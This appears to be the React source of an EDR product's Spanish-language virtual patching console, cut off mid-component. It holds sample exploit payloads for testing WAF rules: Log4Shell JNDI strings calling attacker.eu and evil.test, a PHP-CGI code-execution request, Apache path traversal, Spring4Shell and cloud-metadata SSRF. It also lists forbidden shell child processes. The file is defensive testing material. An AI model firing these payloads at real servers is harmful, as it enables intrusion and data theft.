"use client";

import React, { useEffect, useRef, useState } from 'react';
import {
  ShieldCheck, ShieldAlert, Zap, RefreshCw, Plus, Trash2, Play,
  Lock, Globe, Cpu, AlertTriangle, CheckCircle2, Flame, Radar, Settings2,
  Search, ChevronDown, ChevronRight, Database, ChevronLeft
} from 'lucide-react';
import {
  autoShieldHostCVEs, createVPatchRule, deleteVPatchRule, fetchKEVCatalog,
  fetchVPatchEvents, fetchVPatchExposure, fetchVPatchRules, fetchVPatchStatus,
  refreshKEVFeed, syncVPatchRules, testVPatchPayload, updateVPatchRule
} from '@/lib/api';
import type {
  Agent, KEVEntry, VPatchEvent, VPatchExposureReport, VPatchStatus,
  VPatchTestResult, VirtualPatchRule
} from '@/lib/types';

type SubTab = 'shields' | 'exposure' | 'kev' | 'simulator' | 'events';
type EventFilter = 'all' | 'blocked' | 'detected';
type ExposureFilter = 'all' | 'exposed' | 'detect_only' | 'shielded' | 'kev' | 'ransomware';

const KEV_PAGE_SIZE = 50;

const isBlockedEvent = (action: string) =>
  action === 'blocked' || action === 'rate_limited' || action === 'terminated' || action === 'killed';

const EXPLOIT_PRESETS = [
  {
    label: 'Log4Shell (CVE-2021-44228)',
    rule_id: 'vp-cve-2021-44228-log4shell',
    method: 'GET',
    uri: '/api/login',
    query: '',
    headers: { 'User-Agent': '${jndi:ldap://attacker.eu/exploit}' },
    body: '',
  },
  {
    label: 'PHP-CGI RCE (CVE-2024-4577)',
    rule_id: 'vp-cve-2024-4577-php-cgi',
    method: 'POST',
    uri: '/index.php',
    query: '%ad-d+allow_url_include=1+-d+auto_prepend_file=php://input',
    headers: {},
    body: '<?php system("whoami"); ?>',
  },
  {
    label: 'Apache Path Traversal (CVE-2021-41773)',
    rule_id: 'vp-cve-2021-41773-apache-traversal',
    method: 'GET',
    uri: '/cgi-bin/.%252e/.%252e/.%252e/.%252e/etc/passwd',
    query: '',
    headers: {},
    body: '',
  },
  {
    label: 'Spring4Shell (CVE-2022-22965)',
    rule_id: 'vp-cve-2022-22965-spring4shell',
    method: 'POST',
    uri: '/app/submit',
    query: '',
    headers: {},
    body: 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=shell',
  },
  {
    label: '0-Day SQLi / SSRF Cloud',
    rule_id: 'vp-owasp-sqli-cmdi-ssrf-0day',
    method: 'GET',
    uri: '/api/proxy',
    query: 'url=http://169.254.169.254/latest/meta-data/',
    headers: {},
    body: '',
  },
];

const EU_THREAT_MATRIX = [
  {
    name: 'Explotación acelerada de CVEs perimetrales',
    source: 'ENISA / CCN-CERT',
    detail: 'VPNs, firewalls, servidores web y servicios sin parchear (60% de los accesos iniciales).',
    mitigation: 'Proxy WAF L7 + Microsegmentación de puertos + Radar CISA KEV.',
  },
  {
    name: 'Ransomware y Doble Extorsión',
    source: 'FM CyberSecurity / INCIBE',
    detail: 'Cifrado masivo y exfiltración previa con rclone/megacmd hacia nubes externas.',
    mitigation: 'Regla edr-025 + Escudo lateral RDP/SMB + Anti-Ransomware Canarios/Entropía.',
  },
  {
    name: 'ClickFix / Fake CAPTCHA',
    source: 'ENISA Threat Landscape',
    detail: 'Ingeniería social que induce al usuario a ejecutar PowerShell/mshta desde Explorador.',
    mitigation: 'Regla edr-023 + Scorer clickfix_lure_execution + Contención automática.',
  },
  {
    name: 'Infostealers (robo de sesiones y contraseñas)',
    source: 'INCIBE / ENISA',
    detail: 'Extracción de Login Data/cookies de navegadores y credenciales cloud (.aws/FileZilla).',
    mitigation: 'Regla edr-024 + Secuencia seq-infostealer-exfil.',
  },
  {
    name: 'Campañas DDoS L7 Hacktivistas',
    source: 'FM CyberSecurity / España',
    detail: 'Inundaciones HTTP contra administraciones, banca, energía y transporte.',
    mitigation: 'Escudo Anti-DDoS L7 con rate limiting acotado por IP y bloqueo de escáneres.',
  },
];

export function VirtualPatchingView({
  agents,
  onNotify,
}: {
  agents: Agent[];
  onNotify?: (msg: string, type: 'success' | 'error' | 'warning' | 'info') => void;
}) {
  const [subTab, setSubTab] = useState<SubTab>('shields');
  const [status, setStatus] = useState<VPatchStatus | null>(null);
  const [rules, setRules] = useState<VirtualPatchRule[]>([]);
  const [events, setEvents] = useState<VPatchEvent[]>([]);
  const [exposure, setExposure] = useState<VPatchExposureReport | null>(null);
  const [loading, setLoading] = useState(false);

  const [editingRule, setEditingRule] = useState<VirtualPatchRule | null>(null);
  const [editParentsText, setEditParentsText] = useState('');
  const [editChildrenText, setEditChildrenText] = useState('');
  const [showCreate, setShowCreate] = useState(false);
  const [newName, setNewName] = useState('');
  const [newCVE, setNewCVE] = useState('');
  const [newCategory, setNewCategory] = useState<'http_waf' | 'network_port' | 'runtime_guard' | 'ddos_shield'>('http_waf');
  const [newSeverity, setNewSeverity] = useState<'critical' | 'high' | 'medium'>('critical');
  const [newListen, setNewListen] = useState('0.0.0.0:8088');
  const [newUpstream, setNewUpstream] = useState('http://127.0.0.1:8080');
  const [newPattern, setNewPattern] = useState('');
  const [newPort, setNewPort] = useState('8080');
  const [newCIDRs, setNewCIDRs] = useState('10.0.0.0/8,192.168.0.0/16');
  const [newParents, setNewParents] = useState('httpd.exe,nginx.exe');
  const [newChildren, setNewChildren] = useState('cmd.exe,powershell.exe,sh,bash');

  // Simulator state
  const [simRuleId, setSimRuleId] = useState('');
  const [simMethod, setSimMethod] = useState('GET');
  const [simURI, setSimURI] = useState('/api/login');
  const [simQuery, setSimQuery] = useState('');
  const [simUA, setSimUA] = useState('${jndi:ldap://evil.test/x}');
  const [simBody, setSimBody] = useState('');
  const [simResult, setSimResult] = useState<VPatchTestResult | null>(null);

  // Events detail & filter state
  const [eventFilter, setEventFilter] = useState<EventFilter>('all');
  const [eventSearch, setEventSearch] = useState('');
  const [selectedEventId, setSelectedEventId] = useState<string | null>(null);

  // Exposure detail & filter state
  const [exposureFilter, setExposureFilter] = useState<ExposureFilter>('all');
  const [exposureSearch, setExposureSearch] = useState('');
  const [selectedExposureKey, setSelectedExposureKey] = useState<string | null>(null);

  // CISA KEV catalog state
  const [kevEntries, setKevEntries] = useState<KEVEntry[]>([]);
  const [kevTotal, setKevTotal] = useState(0);
  const [kevQuery, setKevQuery] = useState('');
  const [kevRansomwareOnly, setKevRansomwareOnly] = useState(false);
  const [kevOffset, setKevOffset] = useState(0);
  const [kevLoading, setKevLoading] = useState(false);
  const [selectedKevId, setSelectedKevId] = useState<string | null>(null);

  const sectionRef = useRef<HTMLDivElement | null>(null);
  const eventsTableRef = useRef<HTMLDivElement | null>(null);

  const loadKEVCatalog = async (opts?: { q?: string; ransomware?: boolean; offset?: number }) => {
    setKevLoading(true);
    try {
      const res = await fetchKEVCatalog({
        q: opts?.q ?? kevQuery,
        ransomware: opts?.ransomware ?? kevRansomwareOnly,
        limit: KEV_PAGE_SIZE,
        offset: opts?.offset ?? kevOffset,
      });
      setKevEntries(Array.isArray(res.entries) ? res.entries : []);
      setKevTotal(typeof res.total === 'number' ? res.total : 0);
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error cargando catálogo CISA KEV', 'error');
    } finally {
      setKevLoading(false);
    }
  };

  const scrollToSection = (target: React.RefObject<HTMLDivElement | null>) => {
    setTimeout(() => {
      target.current?.scrollIntoView({ behavior: 'smooth', block: 'start' });
    }, 50);
  };

  const handleOpenBlockedEvents = () => {
    setSubTab('events');
    setEventFilter('blocked');
    scrollToSection(eventsTableRef);
  };

  const handleOpenExposure = () => {
    setSubTab('exposure');
    setExposureFilter('all');
    scrollToSection(sectionRef);
  };

  const handleOpenKEV = () => {
    setSubTab('kev');
    if (kevEntries.length === 0) {
      loadKEVCatalog({ offset: 0 });
    }
    scrollToSection(sectionRef);
  };

  useEffect(() => {
    if (subTab !== 'kev') return;
    const timer = setTimeout(() => {
      loadKEVCatalog({ q: kevQuery, ransomware: kevRansomwareOnly, offset: kevOffset });
    }, 200);
    return () => clearTimeout(timer);
  }, [subTab, kevQuery, kevRansomwareOnly, kevOffset]);

  const loadAll = async () => {
    try {
      const [st, rs, evs, exp] = await Promise.all([
        fetchVPatchStatus(),
        fetchVPatchRules(),
        fetchVPatchEvents(100),
        fetchVPatchExposure(),
      ]);
      setStatus(st);
      setRules(Array.isArray(rs.rules) ? rs.rules : []);
      setEvents(Array.isArray(evs.events) ? evs.events : []);
      setExposure(exp);
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error cargando Escudo CVE', 'error');
    }
  };

  useEffect(() => {
    loadAll();
  }, []);

  const openEditModal = (rule: VirtualPatchRule) => {
    setEditingRule({
      ...rule,
      runtime_guard: rule.runtime_guard ? { ...rule.runtime_guard } : undefined,
    });
    setEditParentsText((rule.runtime_guard?.parent_processes || []).join(', '));
    setEditChildrenText((rule.runtime_guard?.forbidden_children || []).join(', '));
  };

  const handleToggleRule = async (rule: VirtualPatchRule) => {
    if (
      !rule.enabled &&
      rule.category === 'runtime_guard' &&
      (!rule.runtime_guard?.parent_processes || rule.runtime_guard.parent_processes.length === 0)
    ) {
      openEditModal(rule);
      onNotify?.(
        'Configura al menos un proceso padre antes de activar esta guardia runtime, o elimínala si ya no aplica.',
        'warning'
      );
      return;
    }
    setLoading(true);
    try {
      await updateVPatchRule(rule.id, { ...rule, enabled: !rule.enabled });
      onNotify?.(
        !rule.enabled ? `Escudo activado: ${rule.name}` : `Escudo desactivado: ${rule.name}`,
        'success'
      );
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error actualizando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleChangeMode = async (rule: VirtualPatchRule, mode: 'detect' | 'enforce') => {
    setLoading(true);
    try {
      await updateVPatchRule(rule.id, { ...rule, mode });
      onNotify?.(`Modo actualizado a ${mode === 'enforce' ? 'BLOQUEAR' : 'DETECTAR'}`, 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error cambiando modo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleSaveEdit = async () => {
    if (!editingRule) return;
    const payload: VirtualPatchRule = { ...editingRule };
    if (payload.runtime_guard || payload.category === 'runtime_guard') {
      payload.runtime_guard = {
        ...(payload.runtime_guard || {}),
        parent_processes: editParentsText.split(',').map(s => s.trim()).filter(Boolean),
        forbidden_children: editChildrenText.split(',').map(s => s.trim()).filter(Boolean),
      };
    }
    setLoading(true);
    try {
      await updateVPatchRule(payload.id, payload as unknown as Record<string, unknown>);
      onNotify?.('Configuración del escudo guardada y sincronizada', 'success');
      setEditingRule(null);
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error guardando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleDeleteRule = async (rule: VirtualPatchRule) => {
    if (!confirm(`¿Eliminar escudo personalizado "${rule.name}"?`)) return;
    setLoading(true);
    try {
      await deleteVPatchRule(rule.id);
      onNotify?.('Escudo eliminado', 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error eliminando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleSyncAll = async () => {
    setLoading(true);
    try {
      const res = await syncVPatchRules();
      onNotify?.(`Escudos sincronizados con ${res.pushed_agents ?? 0} agente(s)`, 'success');
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error sincronizando', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleRefreshKEV = async () => {
    setLoading(true);
    try {
      const res = await refreshKEVFeed();
      onNotify?.(`Catálogo CISA KEV actualizado (${res.count} CVEs activos)`, 'success');
      await loadAll();
      if (subTab === 'kev') {
        await loadKEVCatalog({ offset: 0 });
      }
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error actualizando CISA KEV', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleApplyRecommended = async (ruleId: string) => {
    const rule = rules.find(r => r.id === ruleId);
    if (!rule) return;
    setLoading(true);
    try {
      await updateVPatchRule(rule.id, { ...rule, enabled: true, mode: 'enforce' });
      onNotify?.(`Blindaje aplicado: ${rule.name}`, 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error aplicando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleAutoShieldHost = async (hostId: string) => {
    setLoading(true);
    try {
      const res = await autoShieldHostCVEs(hostId, { mode: 'enforce' });
      onNotify?.(
        `Host ${hostId}: ${res.shielded_packages} paquete(s) blindados (${res.created_rules} regla(s) creadas, ${res.activated_builtins} integrada(s) activadas)`,
        'success'
      );
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error blindando host', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleCreateCustom = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!newName.trim()) return;
    setLoading(true);
    try {
      const cidrs = newCIDRs.split(',').map(s => s.trim()).filter(Boolean);
      const payload: Record<string, unknown> = {
        name: newName.trim(),
        cve_id: newCVE.trim() || '0-DAY-CUSTOM',
        severity: newSeverity,
        category: newCategory,
        enabled: true,
        mode: 'enforce',
        description: 'Escudo virtual personalizado creado desde consola Sentinel EDR.',
      };
      if (newCategory === 'http_waf' || newCategory === 'ddos_shield') {
        payload.http_shield = {
          listen_addr: newListen.trim(),
          upstream_addr: newUpstream.trim(),
          block_status_code: newCategory === 'ddos_shield' ? 429 : 403,
          rate_limit_per_min: newCategory === 'ddos_shield' ? 120 : 0,
          allowed_cidrs: cidrs,
          patterns: newPattern.trim()
            ? [{ id: 'custom-1', name: 'Patrón personalizado', target: 'any', match_type: 'regex', pattern: newPattern.trim(), case_insensitive: true }]
            : [],
        };
      } else if (newCategory === 'network_port') {
        payload.network_shield = {
          port: Number(newPort) || 8080,
          protocol: 'tcp',
          direction: 'in',
          action: 'restrict_to_cidrs',
          allowed_cidrs: cidrs,
        };
      } else {
        payload.runtime_guard = {
          parent_processes: newParents.split(',').map(s => s.trim()).filter(Boolean),
          forbidden_children: newChildren.split(',').map(s => s.trim()).filter(Boolean),
          auto_contain: true,
        };
      }
      await createVPatchRule(payload);
      setShowCreate(false);
      setNewName('');
      setNewCVE('');
      setNewPattern('');
      onNotify?.('Escudo virtual 0-Day creado y activado', 'success');
      await loadAll();
    } catch (err) {
      onNotify?.(err instanceof Error ? err.message : 'Error creando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const runSimulation = async (preset?: typeof EXPLOIT_PRESETS[number]) => {
    setLoading(true);
    try {
      const res = await testVPatchPayload(
        preset
          ? {
              rule_id: preset.rule_id,
              method: preset.method,
              uri: preset.uri,
              query: preset.query,
              headers: preset.headers,
              body: preset.body,
            }
          : {
              rule_id: simRuleId || undefined,
              method: simMethod,
              uri: simURI,
              query: simQuery,
              headers: simUA ? { 'User-Agent': simUA } : {},
              body: simBody,
            }
      );
      setSimResult(res);
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error ejecutando simulación', 'error');
    } finally {
      setLoading(false);
    }
  };

  const categoryBadge = (cat: string) => {
    switch (cat) {
      case 'http_waf': return { label: 'HTTP WAF', icon: Globe, cls: 'bg-sky-500/15 text-sky-300 border-sky-500/30' };
      case 'network_port': return { label: 'Firewall Puerto', icon: Lock, cls: 'bg-amber-500/15 text-amber-300 border-amber-500/30' };
      case 'runtime_guard': return { label: 'Guardia Runtime', icon: Cpu, cls: 'bg-purple-500/15 text-purple-300 border-purple-500/30' };
      case 'ddos_shield': return { label: 'Anti-DDoS L7', icon: Zap, cls: 'bg-rose-500/15 text-rose-300 border-rose-500/30' };
      default: return { label: cat, icon: ShieldCheck, cls: 'bg-slate-700 text-slate-300 border-slate-600' };
    }
  };

  const sevBadge = (sev: string) => {
    switch (sev) {
      case 'critical': return 'bg-red-500/20 text-red-300 border-red-500/40';
      case 'high': return 'bg-orange-500/20 text-orange-300 border-orange-500/40';
      case 'medium': return 'bg-yellow-500/20 text-yellow-300 border-yellow-500/40';
      default: return 'bg-slate-700 text-slate-300 border-slate-600';
    }
  };

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex flex-wrap items-center justify-between gap-4">
        <div>
          <h2 className="text-2xl font-bold text-white flex items-center gap-2">
            <ShieldCheck className="w-7 h-7 text-emerald-400" />
            Escudo Virtual / CVE Shield
          </h2>
          <p className="text-sm text-slate-400 mt-1">
            Capa externa de mitigación (WAF L7, Anti-DDoS, microsegmentación y guardia runtime) para blindar servicios sin actualizar o CVEs sin parchear por el fabricante.
          </p>
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <button
            onClick={() => setShowCreate(v => !v)}
            className="px-3 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium flex items-center gap-1.5"
          >
            <Plus className="w-4 h-4" />
            Crear Escudo 0-Day
          </button>
          <button
            onClick={handleSyncAll}
            disabled={loading}
            className="px-3 py-2 rounded-lg bg-slate-800 hover:bg-slate-700 border border-slate-600 text-slate-100 text-sm flex items-center gap-1.5"
          >
            <RefreshCw className={`w-4 h-4 ${loading ? 'animate-spin' : ''}`} />
            Sincronizar ({agents.filter(a => a.streamConnected).length})
          </button>
        </div>
      </div>

      {/* KPI Cards */}
      <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
        <button
          type="button"
          onClick={() => {
            setSubTab('shields');
            scrollToSection(sectionRef);
          }}
          className={`text-left bg-slate-900 border rounded-xl p-4 transition-all hover:border-emerald-500/70 hover:bg-slate-800/80 ${
            subTab === 'shields' ? 'border-emerald-500/80 ring-1 ring-emerald-500/40' : 'border-slate-700'
          }`}
        >
          <div className="flex items-center justify-between gap-2">
            <span className="text-xs text-slate-400 uppercase tracking-wider">Escudos Activos</span>
            <span className="text-[11px] text-emerald-400">Ver →</span>
          </div>
          <div className="text-2xl font-bold text-emerald-400 mt-1">
            {status?.active_rules ?? 0} <span className="text-sm text-slate-500 font-normal">/ {status?.total_rules ?? rules.length}</span>
          </div>
          <div className="text-xs text-slate-500 mt-1">
            {status?.enforce_rules ?? 0} bloqueando · {status?.detect_rules ?? 0} detectando
          </div>
        </button>

        <button
          type="button"
          onClick={handleOpenBlockedEvents}
          className={`text-left bg-slate-900 border rounded-xl p-4 transition-all hover:border-rose-500/70 hover:bg-slate-800/80 ${
            subTab === 'events' ? 'border-rose-500/80 ring-1 ring-rose-500/40' : 'border-slate-700'
          }`}
        >
          <div className="flex items-center justify-between gap-2">
            <span className="text-xs text-slate-400 uppercase tracking-wider">Ataques Bloqueados</span>
            <span className="text-[11px] text-rose-400">Ver registros →</span>
          </div>
          <div className="text-2xl font-bold text-rose-400 mt-1">{status?.blocked_events ?? 0}</div>
          <div className="text-xs text-slate-500 mt-1">{status?.total_events ?? 0} eventos registrados</div>
        </button>

        <button
          type="button"
          onClick={handleOpenExposure}
          className={`text-left bg-slate-900 border rounded-xl p-4 transition-all hover:border-amber-500/70 hover:bg-slate-800/80 ${
            subTab === 'exposure' ? 'border-amber-500/80 ring-1 ring-amber-500/40' : 'border-slate-700'
          }`}
        >
          <div className="flex items-center justify-between gap-2">
            <span className="text-xs text-slate-400 uppercase tracking-wider">Exposición CVE / Blindaje</span>
            <span className="text-[11px] text-amber-400">Ver detalle →</span>
          </div>
          <div className="text-2xl font-bold text-amber-400 mt-1">
            {exposure?.total_exposed ?? 0} <span className="text-sm text-slate-500 font-normal">expuestos</span>
          </div>
          <div className="text-xs text-slate-500 mt-1">
            {exposure?.total_shielded ?? 0} blindados ({(exposure?.coverage_percent ?? 0).toFixed(0)}% cobertura)
          </div>
        </button>

        <button
          type="button"
          onClick={handleOpenKEV}
          className={`text-left bg-slate-900 border rounded-xl p-4 transition-all hover:border-sky-500/70 hover:bg-slate-800/80 ${
            subTab === 'kev' ? 'border-sky-500/80 ring-1 ring-sky-500/40' : 'border-slate-700'
          }`}
        >
          <div className="flex items-center justify-between gap-2">
            <span className="text-xs text-slate-400 uppercase tracking-wider">Catálogo CISA KEV</span>
            <span className="text-[11px] text-sky-400">Explorar →</span>
          </div>
          <div className="text-2xl font-bold text-sky-400 mt-1">{status?.kev_count ?? exposure?.kev_count ?? 0}</div>
          <div className="text-xs text-slate-500 mt-1">
            {exposure?.kev_matches ?? 0} coincidencias en flota
          </div>
        </button>
      </div>

      {/* Create Custom 0-Day Shield Form */}
      {showCreate && (
        <form onSubmit={handleCreateCustom} className="bg-slate-900 border border-emerald-600/50 rounded-xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="text-base font-semibold text-white">Nuevo Escudo Virtual 0-Day / CVE sin parchear</h3>
            <button type="button" onClick={() => setShowCreate(false)} className="text-xs text-slate-400 hover:text-white">Cerrar</button>
          </div>
          <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
            <input value={newName} onChange={e => setNewName(e.target.value)} required placeholder="Nombre del escudo" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            <input value={newCVE} onChange={e => setNewCVE(e.target.value)} placeholder="CVE-2026-XXXXX (opcional)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            <select value={newCategory} onChange={e => setNewCategory(e.target.value as typeof newCategory)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
              <option value="http_waf">HTTP WAF (Proxy Inverso)</option>
              <option value="ddos_shield">Anti-DDoS L7 (Rate Limit)</option>
              <option value="network_port">Firewall Puerto (CIDR)</option>
              <option value="runtime_guard">Guardia Runtime (Proceso)</option>
            </select>
            <select value={newSeverity} onChange={e => setNewSeverity(e.target.value as typeof newSeverity)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
              <option value="critical">Crítica</option>
              <option value="high">Alta</option>
              <option value="medium">Media</option>
            </select>
          </div>
          {(newCategory === 'http_waf' || newCategory === 'ddos_shield') && (
            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <input value={newListen} onChange={e => setNewListen(e.target.value)} placeholder="Escucha (ej. 0.0.0.0:8088)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newUpstream} onChange={e => setNewUpstream(e.target.value)} placeholder="Servicio real (http://127.0.0.1:8080)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newPattern} onChange={e => setNewPattern(e.target.value)} placeholder="Regex exploit (ej. /debug/exec|jndi:)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
          )}
          {newCategory === 'network_port' && (
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <input value={newPort} onChange={e => setNewPort(e.target.value)} placeholder="Puerto TCP a proteger (ej. 3389)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newCIDRs} onChange={e => setNewCIDRs(e.target.value)} placeholder="CIDRs permitidos (separados por coma)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
          )}
          {newCategory === 'runtime_guard' && (
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <input value={newParents} onChange={e => setNewParents(e.target.value)} placeholder="Procesos protegidos (httpd.exe,nginx.exe)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newChildren} onChange={e => setNewChildren(e.target.value)} placeholder="Hijos prohibidos (cmd.exe,powershell.exe)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
          )}
          <div className="flex justify-end">
            <button type="submit" disabled={loading} className="px-4 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium">
              Activar Escudo 0-Day
            </button>
          </div>
        </form>
      )}

      {/* Sub-tabs */}
      <div ref={sectionRef} className="flex flex-wrap gap-2 border-b border-slate-700 pb-2">
        {[
          { id: 'shields', label: 'Escudos Virtuales', icon: ShieldCheck },
          { id: 'exposure', label: 'Radar CVE y Exposición', icon: Radar },
          { id: 'kev', label: 'Catálogo CISA KEV', icon: Database },
          { id: 'simulator', label: 'Simulador de Exploits', icon: Play },
          { id: 'events', label: 'Ataques y Bloqueos', icon: Flame },
        ].map(tab => (
          <button
            key={tab.id}
            onClick={() => setSubTab(tab.id as SubTab)}
            className={`px-3 py-2 rounded-lg text-sm font-medium flex items-center gap-2 transition-colors ${
              subTab === tab.id ? 'bg-emerald-600 text-white' : 'text-slate-400 hover:bg-slate-800 hover:text-white'
            }`}
          >
            <tab.icon className="w-4 h-4" />
            {tab.label}
          </button>
        ))}
      </div>

      {/* Sub-tab 1: Shields */}
      {subTab === 'shields' && (
        <div className="space-y-3">
          {rules.map(rule => {
            const badge = categoryBadge(rule.category);
            const BadgeIcon = badge.icon;
            return (
              <div key={rule.id} className={`bg-slate-900 border rounded-xl p-4 ${rule.enabled ? 'border-emerald-600/60' : 'border-slate-700'}`}>
                <div className="flex flex-wrap items-start justify-between gap-3">
                  <div className="space-y-1 flex-1 min-w-[260px]">
                    <div className="flex flex-wrap items-center gap-2">
                      <span className="font-semibold text-white">{rule.name}</span>
                      {rule.cve_id && (
                        <span className="px-2 py-0.5 text-xs font-mono rounded border bg-slate-800 text-emerald-300 border-slate-600">
                          {rule.cve_id}
                        </span>
                      )}
                      <span className={`px-2 py-0.5 text-xs rounded border flex items-center gap-1 ${badge.cls}`}>
                        <BadgeIcon className="w-3 h-3" /> {badge.label}
                      </span>
                      <span className={`px-2 py-0.5 text-xs uppercase rounded border ${sevBadge(rule.severity)}`}>
                        {rule.severity}
                      </span>
                      {rule.category === 'runtime_guard' &&
                        (!rule.runtime_guard?.parent_processes || rule.runtime_guard.parent_processes.length === 0) && (
                          <span className="px-2 py-0.5 text-xs rounded border bg-amber-500/20 text-amber-300 border-amber-500/40 flex items-center gap-1">
                            <AlertTriangle className="w-3 h-3" /> Sin proceso padre
                          </span>
                        )}
                    </div>
                    <p className="text-xs text-slate-400">{rule.description}</p>
                    {((rule.target_products && rule.target_products.length > 0) ||
                      (rule.runtime_guard?.parent_processes && rule.runtime_guard.parent_processes.length > 0)) && (
                      <div className="text-[11px] text-slate-500 flex flex-wrap gap-x-4 gap-y-0.5">
                        {rule.target_products && rule.target_products.length > 0 && (
                          <span>Servicios objetivo: {rule.target_products.join(', ')}</span>
                        )}
                        {rule.runtime_guard?.parent_processes && rule.runtime_guard.parent_processes.length > 0 && (
                          <span>Procesos protegidos: {rule.runtime_guard.parent_processes.join(', ')}</span>
                        )}
                      </div>
                    )}
                  </div>
                  <div className="flex flex-wrap items-center gap-2">
                    <select
                      value={rule.mode}
                      onChange={e => handleChangeMode(rule, e.target.value as 'detect' | 'enforce')}
                      className="bg-slate-800 border border-slate-600 rounded-lg px-2 py-1.5 text-xs text-white"
                    >
                      <option value="detect">Solo Detectar</option>
                      <option value="enforce">Bloquear (Enforce)</option>
                    </select>
                    <button
                      onClick={() => openEditModal(rule)}
                      className="p-2 rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-300"
                      title="Configurar parámetros"
                    >
                      <Settings2 className="w-4 h-4" />
                    </button>
                    <button
                      onClick={() => handleToggleRule(rule)}
                      className={`px-3 py-1.5 rounded-lg text-xs font-medium ${
                        rule.enabled
                          ? 'bg-emerald-600 hover:bg-emerald-500 text-white'
                          : 'bg-slate-700 hover:bg-slate-600 text-slate-200'
                      }`}
                    >
                      {rule.enabled ? 'Activo' : 'Activar'}
                    </button>
                    {!rule.built_in && (
                      <button
                        onClick={() => handleDeleteRule(rule)}
                        className="p-2 rounded-lg bg-red-900/30 hover:bg-red-900/60 text-red-400"
                        title="Eliminar escudo personalizado"
                      >
                        <Trash2 className="w-4 h-4" />
                      </button>
                    )}
                  </div>
                </div>
              </div>
            );
          })}

          {editingRule && (
            <div className="fixed inset-0 bg-black/70 z-50 flex items-center justify-center p-4">
              <div className="bg-slate-900 border border-slate-600 rounded-xl p-5 max-w-lg w-full space-y-4">
                <h3 className="text-lg font-bold text-white">Configurar {editingRule.name}</h3>
                {editingRule.http_shield && (
                  <div className="space-y-2">
                    <label className="block text-xs text-slate-400">Dirección de escucha del proxy (ej. 0.0.0.0:8088)</label>
                    <input
                      value={editingRule.http_shield.listen_addr || ''}
                      onChange={e => setEditingRule({ ...editingRule, http_shield: { ...editingRule.http_shield!, listen_addr: e.target.value } })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                    <label className="block text-xs text-slate-400">Servicio real destino / Upstream (ej. http://127.0.0.1:8080)</label>
                    <input
                      value={editingRule.http_shield.upstream_addr || ''}
                      onChange={e => setEditingRule({ ...editingRule, http_shield: { ...editingRule.http_shield!, upstream_addr: e.target.value } })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                    <label className="block text-xs text-slate-400">Límite de peticiones / min por IP (Anti-DDoS, 0 = sin límite)</label>
                    <input
                      type="number"
                      value={editingRule.http_shield.rate_limit_per_min ?? 0}
                      onChange={e => setEditingRule({ ...editingRule, http_shield: { ...editingRule.http_shield!, rate_limit_per_min: Number(e.target.value) } })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                  </div>
                )}
                {editingRule.network_shield && (
                  <div className="space-y-2">
                    <label className="block text-xs text-slate-400">CIDRs permitidos (separados por coma)</label>
                    <input
                      value={(editingRule.network_shield.allowed_cidrs || []).join(', ')}
                      onChange={e => setEditingRule({
                        ...editingRule,
                        network_shield: {
                          ...editingRule.network_shield!,
                          allowed_cidrs: e.target.value.split(',').map(s => s.trim()).filter(Boolean),
                        },
                      })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                  </div>
                )}
                {(editingRule.category === 'runtime_guard' || editingRule.runtime_guard) && (
